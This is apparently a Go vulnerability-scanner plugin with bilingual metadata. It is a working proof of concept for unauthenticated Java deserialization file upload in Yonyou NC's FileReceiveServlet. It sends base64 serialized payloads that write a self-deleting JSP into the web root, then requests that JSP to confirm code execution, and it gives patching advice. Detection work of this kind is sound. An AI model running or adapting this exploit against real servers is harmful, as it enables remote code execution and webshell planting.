//go:build ignore

// @meta:Name=用友 NC FileReceiveServlet 反序列化任意文件上传漏洞
// @meta:Level=critical
// @meta:CVEId=
// @meta:Description=用友 NC 的 /servlet/FileReceiveServlet 接口在未认证情况下直接反序列化请求体中的 Java 对象，攻击者可通过 FILE_NAME 与 TARGET_FILE_PATH 字段向任意路径写文件（受影响版本可写入 webapps/nc_web 根目录获得 webshell 执行权限）。
// @meta:Description+=本 POC 写入一个仅打印随机数字并自删除的 JSP，随后访问该 JSP 验证回显，确认反序列化任意文件上传并可导致远程代码执行。
// @meta:Solution=升级用友 NC 至官方最新补丁版本；限制 /servlet/FileReceiveServlet 的外部访问；对 webapps 目录与 Web 运行账户做最小权限管控并排查已落地的 JSP 文件。
// @meta:Lang=java
// @meta:Tags=deserialization,fileupload
// @meta:Confidence=90
// @meta:TestDepth=single-domain
// @meta:DefaultLanguage=cn
// @meta:Name.en=Yonyou NC FileReceiveServlet Deserialization Arbitrary File Upload
// @meta:Description.en=The /servlet/FileReceiveServlet endpoint of Yonyou NC deserializes attacker-supplied Java objects without authentication. FILE_NAME and TARGET_FILE_PATH fields allow writing files to arbitrary paths (writing to the webapps/nc_web root yields webshell execution on affected versions).
// @meta:Description.en+=This POC writes a JSP that only prints a random number and deletes itself, then requests it to confirm the upload via the echoed value.
// @meta:Solution.en=Upgrade Yonyou NC to the latest official patch; restrict external access to /servlet/FileReceiveServlet; enforce least privilege on the webapps directory and the web runtime account, and audit for planted JSP files.

package main

import (
	"math/rand"
	"strconv"
	"strings"
	"time"

	"scan"
)

// pload1 为 Java 序列化流前半段（HashMap：FILE_NAME 键与 9 字节文件名占位），pload2 为文件名后缀、TARGET_FILE_PATH（./webapps/nc_web）与流结束标记
const (
	pload1 = "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAACdAAJRklMRV9OQU1FdAAJ"
	pload2 = "LmpzcHQAEFRBUkdFVF9GSUxFX1BBVEh0ABAuL3dlYmFwcHMvbmNfd2VieA=="
)

func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}
	rnd := rand.New(rand.NewSource(time.Now().UnixNano()))
	r1 := 10000 + rnd.Intn(10001) // 固定 5 位数字，与序列化流中 9 字节文件名（5 位数字 + ".jsp"）匹配
	r2 := 1000000000 + rnd.Intn(1000000000)
	r2s := strconv.Itoa(r2)
	name := strconv.Itoa(r1) + ".jsp"
	p1 := scan.Base64Decode(pload1)
	p2 := scan.Base64Decode(pload2)
	if len(p1) == 0 || len(p2) == 0 {
		return
	}
	// JSP 仅打印一个数字并自删除，无持久化影响
	jsp := "<%out.print(\"" + r2s + "\");new java.io.File(application.getRealPath(request.getServletPath())).delete();%>"
	payload := p1 + name[:5] + p2 + jsp
	resp := scan.HTTP("POST", base+"/servlet/FileReceiveServlet", map[string]string{
		"Content-Type": "multipart/form-data;",
	}, payload)
	if resp.StatusCode == 0 {
		return
	}
	resp2 := scan.HTTP("GET", base+"/"+name, map[string]string{
		"Content-Type": "application/x-www-form-urlencoded",
	}, "")
	if resp2.StatusCode == 200 && strings.Contains(resp2.Body, r2s) {
		scan.Report(scan.VulnFinding{
			Name:     "用友 NC FileReceiveServlet 反序列化任意文件上传漏洞",
			Detail:   "用友 NC 的 /servlet/FileReceiveServlet 接口在未认证情况下直接反序列化请求体中的 Java 对象，攻击者可通过 FILE_NAME 与 TARGET_FILE_PATH 字段向任意路径写文件（受影响版本可写入 webapps/nc_web 根目录获得 webshell 执行权限）。",
			Evidence: "POST /servlet/FileReceiveServlet 反序列化写入 webapps/nc_web 根目录 " + name + "，GET /" + name + " 回显 " + r2s + "（该 JSP 访问后自删除）",
			Level:    "critical",
			URL:      resp2.URL,
		})
	}
}
